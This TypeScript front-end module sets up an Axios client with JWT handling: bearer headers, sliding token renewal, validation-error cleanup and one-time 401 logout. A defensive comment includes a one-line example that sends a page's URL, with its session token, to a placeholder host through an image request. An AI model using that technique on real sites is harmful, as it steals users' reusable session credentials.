/** Axios 实例 + JWT 拦截器（携带令牌 / 滑动续期 / 401 统一收敛） */
import axios from 'axios';
import type { AxiosResponse, AxiosError, InternalAxiosRequestConfig } from 'axios';
import { stopAllPollers, TOKEN_STORAGE_KEY } from '../utils/poller';
import i18n from '../i18n';

export const USER_STORAGE_KEY = 'smartkb_user';

/** 后端滑动续期下发新令牌的响应头（backend/middleware.py: RENEW_HEADER） */
const RENEW_HEADER = 'x-renew-token';

/** 与 backend/auth_errors.py 保持一致的 401 原因码 */
export type AuthErrorCode =
  | 'auth_missing'
  | 'token_expired'
  | 'token_invalid'
  | 'token_stale'
  | 'account_missing'
  | 'login_blocked';

/** 会话失效广播事件：App.tsx 监听后统一 forceLogout + 跳登录页 */
export const AUTH_UNAUTHORIZED_EVENT = 'auth:unauthorized';
/** 令牌被后端滑动续期（App 启动后长时间挂机不掉线） */
export const AUTH_TOKEN_RENEWED_EVENT = 'auth:token-renewed';

export interface UnauthorizedDetail {
  code: AuthErrorCode | 'unknown';
  /** 给用户看的一句话（后端 detail 优先） */
  message: string;
  /** true = 被同账号在其他设备登录顶下线 */
  kicked: boolean;
  /** 触发本次失效的请求，便于排查 */
  source?: string;
}

/** 这些接口返回的 401 属于"业务答案"而不是"会话失效"，不能触发跳登录 */
const NOT_A_SESSION_401 = [
  '/api/auth/login',
  '/api/auth/logout',
  '/api/auth/verify-security',
  '/api/auth/reset-password-by-security',
  '/api/auth/security-check/',
];

declare module 'axios' {
  export interface AxiosRequestConfig {
    /** 该请求的 401 不触发全局"停轮询+跳登录"（如启动时静默校验 session） */
    skipAuthHandler?: boolean;
  }
}

const apiClient = axios.create({
  baseURL: '/',
  timeout: 30000,
});

// ── 401 只处理一次：进登录页前，同轮的多个并发请求不再重复广播 ──
let handlingUnauthorized = false;

/** 登录成功 / session 校验通过后调用，让下一次真失效能重新提示 */
export function resetAuthFailureGuard(): void {
  handlingUnauthorized = false;
}

export function getToken(): string | null {
  return localStorage.getItem(TOKEN_STORAGE_KEY);
}

/**
 * 顶层打开就会执行脚本的文档类型。
 *
 * 这些地址**绝不能**带令牌：浏览器把它们当文档渲染时，里面的 JS 读一下
 * `location.search` 就把 `?token=` 拿走了（一句 `new Image().src='//x/?'+location.href`
 * 即可外带），等于把一枚 24h 有效、可复用的会话凭证交给了课件作者。
 * `.svg` 尤其危险 —— 文件中心里教师可上传，管理员点一下「下载」就在自己会话里执行。
 */
const EXECUTABLE_DOC_RE = /\.(?:html?|xhtml|svg|svgz|xml|mht|mhtml)$/i;

/**
 * 给「需要登录才能取到的文件/图片 URL」补上令牌。
 *
 * `<img>` / `<a download>` / CSS `background: url()` 都不会带 Authorization 头，
 * 而画像配图是按人做权限校验的接口（portrait_router 的 /api/portrait/image/{id}），
 * 直接挂 src 必然 401 —— 首页头像与画像页因此整片破图。
 * 后端中间件支持 ?token= 回落（与各 WebSocket 同一口径），故在此统一拼接。
 * 空值、已带 token 的地址原样返回。
 *
 * 例外：可执行文档（HTML/SVG/XML…）不拼令牌，同源请求靠 HttpOnly Cookie 鉴权即可。
 * 这样即便某天它又被 inline 打开，恶意脚本也拿不到可复用的令牌，最多在当前会话里代操作。
 */
export function authedFileUrl(url: string | null | undefined, opts?: { withToken?: boolean }): string {
  if (!url) return '';
  const bare = url.split(/[?#]/)[0];
  if (opts?.withToken !== true && EXECUTABLE_DOC_RE.test(bare)) return url;
  const token = getToken();
  if (!token || /[?&]token=/.test(url)) return url;
  const sep = url.includes('?') ? '&' : '?';
  return `${url}${sep}token=${encodeURIComponent(token)}`;
}

function readHeader(headers: unknown, name: string): string | undefined {
  if (!headers) return undefined;
  const carrier = headers as { get?: (key: string) => unknown };
  const raw = typeof carrier.get === 'function' ? carrier.get(name) : (headers as Record<string, unknown>)[name];
  return typeof raw === 'string' && raw ? raw : undefined;
}

/** 后端滑动续期：把新令牌写回 localStorage，业务侧（WS/SSE/下载）读的都是它 */
function adoptRenewedToken(response: AxiosResponse | undefined): void {
  const renewed = readHeader(response?.headers, RENEW_HEADER);
  if (!renewed || !getToken()) return;   // 未登录时不无中生有地保存令牌
  if (renewed === getToken()) return;
  localStorage.setItem(TOKEN_STORAGE_KEY, renewed);
  window.dispatchEvent(new CustomEvent(AUTH_TOKEN_RENEWED_EVENT, { detail: renewed }));
}

// 请求拦截器：自动添加 JWT（每次都现读 localStorage，续期后立即生效）
apiClient.interceptors.request.use(
  (config: InternalAxiosRequestConfig) => {
    // C2: 让后端错误文案跟随界面语言（登录页/找回密码等直接展示 detail 的提示）
    config.headers['Accept-Language'] = i18n.language || 'zh-CN';
    const token = getToken();
    if (token) {
      config.headers.Authorization = `Bearer ${token}`;
    } else if (typeof config.headers?.delete === 'function') {
      // 凭证已被清掉时别再带上残留的 Authorization，否则每轮请求都白挨一次 401
      config.headers.delete('Authorization');
    }
    return config;
  },
  (error: AxiosError) => Promise.reject(error)
);

/**
 * FastAPI 请求校验失败（422）的 detail 是「对象数组」：`[{type, loc, msg, input}]`。
 * 各页面统一用 `message.error(err.response.data.detail)` 弹提示，而 antd message 会把
 * 内容当 React 子节点渲染 —— 对象数组直接触发 React #31「Objects are not valid as a
 * React child」，异常冒到全局 ErrorBoundary，整页白屏（活动监控 → 对话作业「查看完成情况」
 * 被 422 打崩就是这么来的）。
 * 这里统一压成一句可读文本写回 detail；原始数组另存 detail_raw，少数需要结构化判断的调用读它。
 */
function normalizeValidationDetail(error: AxiosError): void {
  const data = error.response?.data as { detail?: unknown; detail_raw?: unknown } | undefined;
  if (!data || typeof data !== 'object' || !Array.isArray(data.detail)) return;
  const raw: unknown[] = data.detail;
  data.detail_raw = raw;
  const text = raw
    .map((item) => {
      if (typeof item === 'string') return item;
      const it = item as { loc?: unknown; msg?: unknown } | null;
      const loc = Array.isArray(it?.loc)
        ? it.loc.filter((seg) => seg !== 'body' && seg !== 'query' && seg !== 'path').join('.')
        : '';
      const msg = typeof it?.msg === 'string' ? it.msg : JSON.stringify(item);
      return loc ? `${loc}: ${msg}` : msg;
    })
    .filter(Boolean)
    .join('；');
  data.detail = text || '请求参数不合法';
}

// 响应拦截器：滑动续期收新令牌；401 一律"停轮询 + 清凭证 + 广播跳登录"
apiClient.interceptors.response.use(
  (response: AxiosResponse) => {
    adoptRenewedToken(response);
    return response;
  },
  (error: AxiosError) => {
    adoptRenewedToken(error.response);
    normalizeValidationDetail(error);
    if (error.response?.status === 401) {
      handleUnauthorized(error);
    }
    return Promise.reject(error);
  }
);

function handleUnauthorized(error: AxiosError): void {
  const config = error.config as InternalAxiosRequestConfig | undefined;
  const url = config?.url || '';
  if (config?.skipAuthHandler) return;
  if (NOT_A_SESSION_401.some((path) => url.includes(path))) return;

  const data = error.response?.data as
    | { code?: unknown; detail?: unknown }
    | undefined;
  const code = typeof data?.code === 'string' ? (data.code as AuthErrorCode) : 'unknown';
  const detail = typeof data?.detail === 'string' ? data.detail : '';

  // 老后端/反代直接吐 401 时没有 code，按"未登录"兜底处理
  const kicked =
    code === 'token_stale' ||
    detail.includes('已在其他地方登录') ||
    detail.includes('其他设备登录') ||
    detail.includes('已在其他设备登录');
  const message =
    (kicked ? '您的账号已在其他设备登录，您已下线' : '') ||
    detail ||
    '登录已过期，请重新登录';

  // 关键一步：先把所有轮询停掉，避免"每 30 秒三连发 401"刷屏
  stopAllPollers();

  if (handlingUnauthorized) return;
  handlingUnauthorized = true;

  localStorage.removeItem(TOKEN_STORAGE_KEY);
  localStorage.removeItem(USER_STORAGE_KEY);

  const payload: UnauthorizedDetail = { code, message, kicked, source: url };
  window.dispatchEvent(new CustomEvent(AUTH_UNAUTHORIZED_EVENT, { detail: payload }));
}

export default apiClient;
